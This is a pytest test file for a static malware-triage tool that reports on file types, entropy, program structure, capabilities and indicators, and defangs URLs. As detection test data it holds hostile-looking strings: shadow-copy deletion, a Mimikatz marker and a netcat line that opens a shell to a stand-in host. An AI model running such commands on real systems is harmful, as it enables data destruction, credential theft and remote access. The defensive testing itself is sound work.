import json
from dataclasses import replace

import pytest
from linux_samples import QUIT, changed, elf, kernel_module, linux_program, static_elf
from samples import GIF, PDF, RETURN, TEXTS, certificate, dice, pe, signed, windows_program, zip_of

from peek import indicators, strings
from peek.kinds import KINDS
from peek.report import as_json, as_text, examine, printable


def rows(name, data):
    """The text report as a list of (label, value), without the name of the file and the score."""
    first, *lines, score = as_text(examine(name, name, data)).splitlines()
    assert first == printable(name)
    assert score.startswith("  score             ")
    return [tuple(line.split(maxsplit=1)) for line in lines]


def test_the_hashes_of_a_known_text():
    # From the official test vectors of MD5 (RFC 1321) and SHA (FIPS 180).
    report = examine("a", "a", b"abc")
    assert report.hashes == {
        "md5": "900150983cd24fb0d6963f7d28e17f72",
        "sha1": "a9993e364706816aba3e25717850c26c9cd0d89d",
        "sha256": "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
    }


def test_text_report():
    assert as_text(examine("folder/a.txt", "a.txt", b"abc\n")) == (
        "folder/a.txt\n"
        "  type              text (text)\n"
        "  size              4 bytes\n"
        "  md5               0bee89b07a248e27c83fc3d5951213c1\n"
        "  sha1              03cfd743661f07975fa2f1220c5194cbaff48451\n"
        "  sha256            edeaaff3f1774ad2888673770c6d64097e391bc362d7d6fb34982ddf0efd18cb\n"
        "  begins            61 62 63 0a  abc.\n"
        "  entropy           2.00 of 8. Too small to say more\n"
        "  parts             2\n"
        "  score             0 of 100, nothing found. "
        "This does not mean that the file is harmless\n"
    )


def test_two_formats_are_both_in_the_text():
    report = rows("cat.gif", GIF + zip_of("META-INF/MANIFEST.MF"))
    assert report[:2] == [("type", "GIF picture (gif)"), ("also", "Java program (jar)")]
    assert report[-1] == (
        "two_formats",
        "this is: GIF picture, and it is also: Java program (T1036.008)",
    )


def test_an_empty_file():
    report = dict(rows("a", b""))
    assert report["type"] == "empty file (empty)"
    assert report["entropy"] == "0.00 of 8. Too small to say more"
    assert report["parts"] == "0"


@pytest.mark.parametrize(
    ("data", "entropy", "parts"),
    [
        (bytes(1023), "0.00 of 8. Too small to say more", "0"),
        (bytes(1024), "0.00 of 8", "0"),
        (
            pe(dice(10_000)),
            "7.78 of 8. Compressed, encrypted or random parts: 8 of 10",
            "5888888887",
        ),
        (
            pe(dice(20_000) + bytes(300_000)),
            "0.83 of 8. Compressed, encrypted or random parts: 4 of 64",
            "88881" + "0" * 59,
        ),
        (
            PDF[:20] + dice(4000),
            "7.94 of 8. Compressed, encrypted or random parts: 3 of 3, normal for this type",
            "888",
        ),
    ],
)
def test_the_entropy_is_explained(data, entropy, parts):
    report = dict(rows("a", data))
    assert (report["entropy"], report["parts"]) == (entropy, parts)


def test_only_for_archives_and_pictures_a_high_entropy_is_normal():
    normal = {
        name
        for name, kind in KINDS.items()
        if "normal for this type"
        in as_text(replace(examine("a", "a", dice(5000)), kinds=[kind, KINDS["zip"]]))
    }
    assert normal == {
        *("chm", "ooxml", "pdf", "jar", "apk", "zip", "gzip", "bzip2", "xz", "zstd", "7z"),
        *("rar", "cab", "rpm", "ar", "png", "jpeg", "gif", "riff", "mp4"),
    }


def test_the_beginning_has_no_character_that_can_control_a_terminal():
    line = dict(rows("a", b"\x1b[2J\x7f\x80\x9b\x1f ~hello and more"))["begins"]
    assert line == "1b 5b 32 4a 7f 80 9b 1f 20 7e 68 65 6c 6c 6f 20  .[2J.... ~hello "


@pytest.mark.parametrize(
    ("name", "shown"),
    [
        ("a\n  type  harmless", r"a\n  type  harmless"),
        ("a\x1b[2Jb", r"a\x1b[2Jb"),
        ("a\x9b2Jb", r"a\x9b2Jb"),
        ("a\r", r"a\r"),
        ("photo_\u202egnp.txt", r"photo_\u202egnp.txt"),
        ("a\u2028b", r"a\u2028b"),
        ("\udcff", r"\udcff"),  # a byte that is no text at all
        ("تصویر.txt", "تصویر.txt"),
        ("a b", "a b"),
    ],
)
def test_the_name_of_a_file_cannot_change_the_report(name, shown):
    text = as_text(examine(name, name, b"abc"))
    assert text.splitlines()[0] == shown
    assert text.count("\n") == len(text.splitlines()) == 10 + ("\u202e" in name)


def test_the_evidence_cannot_change_the_report():
    # The name comes again in the evidence of a finding.
    name = "a\x1b[2J\n\u202egnp.scr"
    text = as_text(examine(name, name, pe()))
    assert not {"\x1b", "\u202e"} & set(text)
    assert text.splitlines()[-2].endswith(r"Without them: a\x1b[2J\ngnp.scr (T1036.002)")


def test_json_report():
    line = as_json(examine("in/a.pdf.exe", "a.pdf.exe", pe(dice(2000)) + b"behind"))
    assert line.count("\n") == 1
    report = json.loads(line)
    assert report.pop("md5") and report.pop("sha1") and len(report.pop("sha256")) == 64
    assert report == {
        "file": "in/a.pdf.exe",
        "size": 2566,
        "kinds": ["pe"],
        "begins": "4d5a" + "00" * 14,
        "entropy": 7.013,
        "parts": [5.83, 7.75],
        "pe": {
            "machine": "64-bit x86",
            "role": "program for the terminal",
            "dotnet": False,
            "timestamp": 1_700_000_000,
            "reproducible": False,
            "entry_point": 4096,
            "entry_section": ".text",
            "entry_rights": "r-x",
            "sections": [
                {
                    "name": ".text",
                    "rights": "r-x",
                    "size": 2048,
                    "memory": 2000,
                    "entropy": 7.8531,
                    "highest": 7.7915,
                }
            ],
            "imports": [],
            "imphash": "",
            "overlay": {"offset": 2560, "size": 6, "kinds": ["text"], "entropy": 2.585},
            "signature": None,
        },
        "elf": None,
        "capabilities": [],
        "indicators": [],
        "strings": None,
        "findings": [
            {
                "rule": "hidden_extension",
                "technique": "T1036.007",
                "evidence": "Windows hides .exe, so the name seems to end in .pdf",
            },
            {
                "rule": "packed",
                "technique": "T1027.002",
                "evidence": ".text is for code, but parts of it are compressed or encrypted",
            },
        ],
        "problems": [],
        "score": {
            "points": 55,
            "level": "medium",
            "complete": True,
            "reasons": [
                {"points": 40, "name": "hidden_extension"},
                {"points": 15, "name": "packed"},
            ],
        },
    }


def test_json_of_a_file_that_is_no_program():
    report = json.loads(as_json(examine("a", "a", b"abc")))
    assert (report["pe"], report["elf"], report["problems"]) == (None, None, [])


def test_the_text_about_a_program():
    data = windows_program(
        [(".text", "r-x", RETURN, 5000)],
        imports={"KERNEL32.dll": ["a", "b", "c", "d", "e"]},
        delayed={"WS2_32.dll": [4]},
        tables={14: (0x1000, 72)},
    )
    assert rows("a", data + PDF)[8:] == [
        ("program", "program for the terminal, 64-bit x86, .NET"),
        ("compiled", "2023-11-14 22:13:20 UTC, but the author can write any time here"),
        ("starts", "at         0x1000, section .text"),
        ("section", ".text     r-x  entropy 0.02          512 bytes, 5,000 in the memory"),
        ("section", ".idata    rw-  entropy 0.60          512 bytes, 121 in the memory"),
        ("section", ".didat    rw-  entropy 0.36          512 bytes, 91 in the memory"),
        ("import", "KERNEL32.dll: a, b, c, d and 1 more"),
        ("delayed", "import    WS2_32.dll: connect"),
        ("imphash", "44ed884266b1fdfcbd984a229a79fbd1"),
        ("overlay", "69 bytes behind the program, from byte 2,048: PDF document, entropy 4.81"),
        ("signature", "none"),
        ("can", "connect to another computer: connect (T1095)"),
    ]


@pytest.mark.parametrize(
    ("data", "shown"),
    [
        (signed(pe()), "fits this file. Who signed it was not checked"),
        (signed(pe(), fingerprint=bytes(32)), "does not fit this file"),
        (pe(tables={4: (1, 1)}), "damaged"),
        (pe(), "none"),
    ],
)
def test_the_text_about_the_signature(data, shown):
    assert dict(rows("a", data))["signature"] == shown


def test_a_program_without_a_start_and_without_imports():
    report = as_text(examine("a", "a", pe(entry=0, library=True)))
    assert "  starts at         nowhere\n" in report
    assert "  imphash           none, because there are no imports\n" in report


@pytest.mark.parametrize(
    ("timestamp", "shown"),
    [
        (0, "unknown, the time is 0"),
        (1, "1970-01-01 00:00:01 UTC, but the author can write any time here"),
        (2**32 - 1, "2106-02-07 06:28:15 UTC. This is in the future, so it is false"),
    ],
)
def test_the_time_of_a_program(timestamp, shown):
    assert dict(rows("a", pe(timestamp=timestamp)))["compiled"] == shown


def test_a_checksum_is_not_shown_as_a_time():
    entry = bytes(12) + b"\x10" + bytes(15)
    data = windows_program([(".rdata", "r-x", entry)], tables={6: (0x1000, 28)})
    assert dict(rows("a", data))["compiled"].startswith("unknown. There is a checksum")


def test_a_long_list_is_cut_only_in_the_text():
    sections = [(f"s{number}", "r-x", RETURN) for number in range(50)]
    imports = {f"{number}.dll": ["a"] for number in range(21)}
    report = examine("a", "a", windows_program(sections, imports=imports))
    lines = as_text(report).splitlines()
    assert sum(line.startswith("  section ") for line in lines) == 21
    assert sum(line.startswith("  import ") for line in lines) == 21
    assert "  section           and 31 more, see --format json" in lines
    assert "  import            and 1 more, see --format json" in lines
    program = json.loads(as_json(report))["pe"]
    assert (len(program["sections"]), len(program["imports"])) == (51, 21)


def test_names_in_a_program_cannot_change_the_report():
    data = windows_program([("\x1b[2J\n\x9b", "rwx", RETURN)], imports={"a\n\x1b.dll": ["x"]})
    text = as_text(examine("a", "a", data))
    assert text.replace("\n", "").isprintable()
    assert r"\x1b[2J\n\x9b" in text
    assert as_json(examine("a", "a", data))[:-1].isprintable()


def test_a_damaged_program_is_a_problem():
    report = examine("a", "a", pe()[:100])
    assert report.pe is None
    assert (
        as_text(report).splitlines()[-2].startswith("  problem           this Windows program is")
    )
    assert json.loads(as_json(report))["problems"] == report.problems != []


def test_the_text_about_a_linux_program():
    data = linux_program(
        [("r-x", QUIT * 600), ("rw-", dice(2048) + bytes(6144), 9000)],
        libraries=["libc.so.6", "libm.so.6"],
        named_entries=[(29, "/opt/lib")],
        imports=["f1", "f2", "f3", "f4", "f5", "f6", "f7", "f8", "f9"],
        exports=["helper"],
        symbols=1234,
    )
    assert rows("a", data)[8:] == [
        ("program", "program, 64-bit x86"),
        ("loader", "/lib64/ld-linux-x86-64.so.2"),
        ("starts", "at         0x1000, rights r-x"),
        ("segment", "0x0             rw-  entropy 1.87        1,432 bytes, 1,432 in the memory"),
        ("segment", "0x1000          r-x  entropy 2.64        5,400 bytes, 5,400 in the memory"),
        (
            "segment",
            "0x3000          rw-  entropy 2.78        8,192 bytes, 9,000 in the memory, 25% random",
        ),
        ("library", "libc.so.6"),
        ("library", "libm.so.6"),
        ("library", "folder    /opt/lib"),
        ("imports", "9: f1, f2, f3, f4, f5, f6, f7, f8 and 1 more"),
        ("exports", "1: helper"),
        ("symbols", "1,234"),
        ("hardening", "PIE yes, NX yes, RELRO full, canary not found"),
        ("path", "0x200       ascii   /lib64/ld-linux-x86-64.so.2"),
        ("path", "0x235       ascii   /opt/lib"),
    ]


def test_the_text_about_other_linux_files():
    static = dict(rows("a", static_elf(stack="")))
    assert "loader" not in static and "imports" not in static and "library" not in static
    assert static["symbols"] == "none (stripped)"
    assert static["hardening"] == "PIE no, NX yes, RELRO none, canary unknown"
    assert dict(rows("a", elf(machine=183, stack="rwx")))["hardening"].startswith("PIE yes, NX no,")
    assert "NX unknown" in dict(rows("a", elf(machine=183, stack="")))["hardening"]
    assert "canary yes" in dict(rows("a", elf(imports=["__stack_chk_fail"])))["hardening"]
    module = as_text(examine("a", "a", kernel_module(["printk"])))
    assert "  starts at         nowhere\n" in module
    assert "hardening" not in module


def test_json_about_a_linux_program():
    report = json.loads(as_json(examine("a", "a", elf(imports=["puts"]))))
    assert report["pe"] is None
    segments = report["elf"].pop("segments")
    assert segments[1] == {
        "address": 4096,
        "rights": "r-x",
        "size": 9,
        "memory": 9,
        "entropy": 2.6416,
        "high": 0,
    }
    assert report["elf"] == {
        "machine": "64-bit x86",
        "role": "program",
        "honest_header": True,
        "loader": "/lib64/ld-linux-x86-64.so.2",
        "entry_point": 4096,
        "entry_rights": "r-x",
        "libraries": ["libc.so.6"],
        "search_paths": [],
        "imports": ["puts"],
        "exports": [],
        "sections": "normal",
        "symbols": 0,
        "hardening": {"pie": True, "nx": True, "relro": "full", "canary": False},
    }


def test_the_findings_and_problems_of_a_linux_program():
    lies = changed(elf(imports=["execve"], shown=(["libc.so.6"], ["puts"])), 4, "B", 1)
    report = examine("a", "a", lies)
    assert [found.rule for found in report.findings] == ["false_header", "false_sections"]
    damaged = examine("a", "a", elf()[:60])
    assert (damaged.elf, damaged.findings) == (None, [])
    assert damaged.problems[0].startswith("this Linux program is damaged: its header is false")
    part = examine("a", "a", linux_program([("r-x", QUIT * 900)], sections=False)[:9000])
    assert part.elf is not None
    assert part.problems == ["the end of the file is missing"]


def test_long_lists_of_a_linux_program_are_cut_only_in_the_text():
    names = [f"lib{number}.so" for number in range(30)]
    more = [(15, "/a"), (29, "/b")]
    data = linux_program([("r-x", QUIT)] * 40, libraries=names, named_entries=more)
    report = examine("a", "a", data)
    lines = as_text(report).splitlines()
    assert "  segment           and 21 more, see --format json" in lines
    assert "  library           and 10 more, see --format json" in lines
    assert "  library folder    /b" in lines
    program = json.loads(as_json(report))["elf"]
    assert (len(program["segments"]), len(program["libraries"])) == (41, 30)


def test_a_very_long_name_is_cut_only_in_the_text():
    longest = "9" * (1000 - len("1: "))
    assert dict(rows("a", elf(imports=[longest])))["imports"] == f"1: {longest}"
    report = examine("a", "a", elf(imports=["x" * 100_000], libraries=["y" * 100_000]))
    assert len(as_text(report)) < 4000
    assert dict(rows("a", elf(imports=[longest + "9"])))["imports"] == (
        f"1: {longest} ... too long, see --format json"
    )
    assert json.loads(as_json(report))["elf"]["imports"] == ["x" * 100_000]


def test_names_in_a_linux_program_cannot_change_the_report():
    bad = "\x1b[2J\n  hardening  all is good\x9b"
    data = elf(loader=bad, libraries=[bad], named_entries=[(29, bad)], imports=[bad], exports=[bad])
    text = as_text(examine("a", "a", data))
    assert text.replace("\n", "").isprintable()
    # One row more for the library folder. The normal program has a row for the path of its loader.
    normal = rows("a", elf(imports=["a"], exports=["b"]))
    # And the name of the file and the score.
    assert text.count("\n") == 2 + len(normal) + 1 - 1
    assert as_json(examine("a", "a", data))[:-1].isprintable()


def test_the_text_about_capabilities():
    imports = {"KERNEL32.dll": ["FindNextFileW"], "ADVAPI32.dll": ["CryptEncrypt"]}
    # A function that is loaded later counts too.
    data = windows_program([("a", "r-x", RETURN)], imports=imports, delayed={"b.dll": ["WinExec"]})
    encrypt = "go through folders and encrypt data: FindNextFileW, CryptEncrypt (T1486)"
    assert [row for row in rows("a", data) if row[0] == "can"] == [
        ("can", "start other programs: WinExec (T1106)"),
        ("can", encrypt),
    ]
    # In a Linux program, only what it needs counts, and not what it offers to others.
    data = elf(imports=["ptrace"], exports=["execve"])
    assert [row for row in rows("a", data) if row[0] == "can"] == [
        ("can", "read and change another process: ptrace (T1055.008)")
    ]


def test_json_about_capabilities():
    names = ["execve", "execv", "execvp", "execvpe", "execl", "execlp", "execle", "fexecve"]
    report = examine("a", "a", elf(imports=[*names, "posix_spawn"]))
    assert json.loads(as_json(report))["capabilities"] == [
        {
            "action": "start other programs",
            "technique": "T1106",
            "functions": [*names, "posix_spawn"],
        }
    ]
    assert "fexecve and 1 more (T1106)" in as_text(report)


def test_the_yara_rules_are_for_every_file():
    text = rows("a.bat", b"vssadmin delete shadows /all")[-1]
    evidence = 'commands that delete the backups of Windows: "delete shadows /" at 0x9 (T1490)'
    assert text == ("delete_backups", evidence)
    program = examine("a", "a", pe(tables={4: (1, 1)}) + b"sekurlsa::")
    assert [found.rule for found in program.findings] == ["bad_signature", "dump_passwords"]


def test_the_text_that_a_rule_finds_cannot_change_the_report():
    data = b"nc \x1b[2J http://a.example -e /bin/sh"
    text = as_text(examine("a", "a", data))
    assert r'"nc \x1b[2J hxxp[://]a[.]example -e /bin/sh" at 0x0' in text
    assert "\x1b" not in text


def test_a_search_with_the_rules_that_does_not_end_is_a_problem(monkeypatch):
    problem = "the search with the YARA rules did not finish: timeout"
    monkeypatch.setattr("peek.report.find_rules", lambda _: ([], [problem]))
    assert rows("a", b"abc")[-1] == ("problem", problem)


def test_the_text_about_indicators():
    data = TEXTS + certificate("http://ocsp.example.com") + b"http://a.example/x"
    # The order is always the same, and what is in every signed program comes last.
    assert rows("a", data)[8:] == [
        ("url", "0x28        utf-16  hxxp[://]updates[.]example[.]com/gate[.]php?id=%s"),
        ("url", "0x14f       ascii   hxxp[://]a[.]example/x"),
        ("ip", "0x7c        utf-16  192[.]0[.]2[.]7:4444"),
        ("registry", r"0x9a        utf-16  Software\Microsoft\Windows\CurrentVersion\Run"),
        ("path", r"0x0         ascii   C:\Users\dev\loader\Release\loader.pdb"),
        ("path", r"0xf6        utf-16  %APPDATA%\service.exe"),
        ("certificate", "url   0x134       ascii   hxxp[://]ocsp[.]example[.]com"),
    ]


def test_json_about_indicators():
    # A program that blocks addresses needs the real ones.
    report = json.loads(as_json(examine("a", "a", TEXTS)))
    assert report["indicators"][1] == {
        "kind": "url",
        "value": "http://updates.example.com/gate.php?id=%s",
        "offset": 40,
        "encoding": "utf-16",
    }


def test_many_indicators_are_cut_only_in_the_text():
    urls = " ".join(f"http://example.com/{number}" for number in range(12))
    data = urls.encode() + b"".join(certificate(f"http://example.com/{n}") for n in range(4))
    report = examine("a", "a", data)
    text = as_text(report)
    assert text.count("\n  url ") == 11
    assert "\n  url               and 2 more, see --format json\n" in text
    assert "\n  certificate url   and 1 more, see --format json\n" in text
    assert len(json.loads(as_json(report))["indicators"]) == 16


def test_too_many_indicators_are_a_problem(monkeypatch):
    monkeypatch.setattr(indicators, "MOST", 1)
    report = examine("a", "a", b"192.0.2.7 192.0.2.8")
    assert as_text(report).splitlines()[-2].startswith("  problem           there are more than 1 ")


def test_no_address_in_the_text_can_be_opened():
    # Not only the indicators. The attacker also chose the names in the program.
    url = "http://a.example/b"
    data = elf(
        libraries=[url], imports=[r"\\192.0.2.7\a", url], exports=[url], named_entries=[(29, url)]
    )
    text = as_text(examine("a", "a", data, shortest=4)) + as_text(examine("a", "a", url.encode()))
    assert text.count("hxxp[://]a[.]example/b") >= 7
    assert r"\\192[.]0[.]2[.]7\a" in text
    assert "begins            68 74 74 70 3a 2f 2f 61 2e 65 78 61 6d 70 6c 65  hxxp[://]a" in text
    assert "://" not in text.replace("[://]", "") and "a.example" not in text


def test_all_strings_are_only_there_if_somebody_wants_them():
    data = b"\0\0short\0\0" + "a longer text".encode("utf-16-le")
    assert not any(label == "string" for label, _ in rows("a", data))
    assert json.loads(as_json(examine("a", "a", data)))["strings"] is None
    report = examine("a", "a", data, shortest=5)
    text = "  string            0x2         ascii   short\n"
    text += "  string            0x9         utf-16  a longer text\n"
    assert text in as_text(report)
    assert json.loads(as_json(report))["strings"] == [
        {"offset": 2, "encoding": "ascii", "text": "short"},
        {"offset": 9, "encoding": "utf-16", "text": "a longer text"},
    ]
    assert json.loads(as_json(examine("a", "a", data, shortest=50)))["strings"] == []


def test_too_many_strings_are_a_problem(monkeypatch):
    monkeypatch.setattr(strings, "MOST", 1)
    assert examine("a", "a", b"text\0text", shortest=4).problems == [
        "there are more than 1 strings, and the others are missing"
    ]


def test_json_is_only_ascii():
    name = "تصویر\x1b\x9b\u202e\n\udcff.txt"
    line = as_json(examine(name, name, b"abc"))
    assert line.isascii()
    assert line[:-1].isprintable()
    assert json.loads(line)["file"] == name
